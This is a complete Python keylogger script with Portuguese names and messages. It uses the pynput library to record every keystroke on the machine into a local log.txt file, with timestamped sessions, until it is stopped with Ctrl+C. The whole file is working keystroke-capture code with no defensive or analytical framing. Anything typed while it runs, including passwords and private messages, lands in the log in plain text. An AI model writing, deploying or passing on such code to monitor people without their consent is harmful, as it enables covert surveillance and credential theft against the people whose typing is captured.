from datetime import datetime
from pathlib import Path
from pynput import keyboard

BASE_DIR = Path(__file__).resolve().parent
LOG_PATH = BASE_DIR / "log.txt"

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}

TECLAS_ESPECIAIS = {
    keyboard.Key.space: " ",
    keyboard.Key.enter: "\n",
    keyboard.Key.tab: "\t",
    keyboard.Key.backspace: "[BACKSPACE]",
    keyboard.Key.esc: " [ESC] ",
}


def formatar_tecla(key) -> str:
    if key in IGNORAR:
        return ""

    char = getattr(key, "char", None)
    if char is not None:
        return char

    if key in TECLAS_ESPECIAIS:
        return TECLAS_ESPECIAIS[key]

    return f"[{key.name if hasattr(key, 'name') else key}] "


def gravar_log(conteudo: str) -> None:
    if not conteudo:
        return
    with open(LOG_PATH, "a", encoding="utf-8") as arquivo:
        arquivo.write(conteudo)
        arquivo.flush()


def on_press(key) -> None:
    try:
        texto = formatar_tecla(key)
        gravar_log(texto)
    except Exception as erro:
        gravar_log(f"\n[ERRO_CALLBACK: {erro}]\n")


def main() -> None:
    gravar_log(f"\n\n--- Sessão: {datetime.now().isoformat(timespec='seconds')} ---\n")
    print(f"Monitoramento iniciado. Log em: {LOG_PATH}")
    print("Pressione Ctrl + C no terminal para encerrar.")

    try:
        with keyboard.Listener(on_press=on_press) as listener:
            listener.join()
    except KeyboardInterrupt:
        print("\nEncerrado pelo usuário.")


if __name__ == "__main__":
    main()
